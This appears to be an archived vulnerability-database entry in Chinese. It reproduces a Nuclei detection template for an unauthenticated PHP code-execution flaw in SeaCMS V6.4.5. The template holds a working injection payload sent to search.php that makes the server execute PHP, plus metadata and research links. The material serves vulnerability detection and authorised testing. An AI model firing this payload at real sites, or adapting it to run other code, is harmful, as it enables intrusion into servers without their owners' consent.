---
title: 'seacms-rce: SeaCMS V6.4.5 RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: seacms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/seacms-rce.yaml
biupoc_url: https://poc.biu.life/ti/b8tYAzkTaiEv1tnNeWs-5N_085GmktZ1HHjjS-llHPaSkqWXOaYmIRiVca3924rL_9uQuXk
references:
- https://www.cnblogs.com/ffx1/p/12653597.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Seacms/Seacms%20V6.45%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://www.cnblogs.com/hac425/p/9416779.html
- https://cyc1e183.github.io/2018/12/20/Seacms-6-54-6-55-%E4%BB%BB%E6%84%8F%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
- https://blog.csdn.net/solitudi/article/details/117413102
---

# seacms-rce: SeaCMS V6.4.5 RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/b8tYAzkTaiEv1tnNeWs-5N_085GmktZ1HHjjS-llHPaSkqWXOaYmIRiVca3924rL_9uQuXk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：seacms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability in SeaCMS allows remote unauthenticated attackers to execute arbitrary PHP code.

## PoC

```yaml
id: seacms-rce

info:
  name: SeaCMS V6.4.5 RCE
  author: pikpikcu
  severity: high
  description: A vulnerability in SeaCMS allows remote unauthenticated attackers to execute arbitrary PHP code.
  reference:
    - https://mengsec.com/2018/08/06/SeaCMS-v6-45%E5%89%8D%E5%8F%B0%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
  metadata:
    max-request: 1
  tags: seacms,rce,vuln

http:
  - method: POST
    path:
      - '{{BaseURL}}/search.php?searchtype=5'

    body: "searchtype=5&order=}{end if} {if:1)echo md5('seacms');if(1}{end if}"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "b1e597fa44dfd7669966bfab04eeb8ea"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100d2a1d73969bf522bef3c6b96580cd2f53adc354eac8f50b1ca2b95a944c99f0b022100ddf0cf8c3c27f4472f3e44c189326aacac7d5df73fb5fa392109ef78455e2c8d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seacms-rce-seacms-v6-4-5-rce.yaml`](../../pocs/2025/2025_seacms-rce-seacms-v6-4-5-rce.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/seacms-rce.yaml
- https://www.cnblogs.com/ffx1/p/12653597.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Seacms/Seacms%20V6.45%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://www.cnblogs.com/hac425/p/9416779.html
- https://cyc1e183.github.io/2018/12/20/Seacms-6-54-6-55-%E4%BB%BB%E6%84%8F%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
- https://blog.csdn.net/solitudi/article/details/117413102
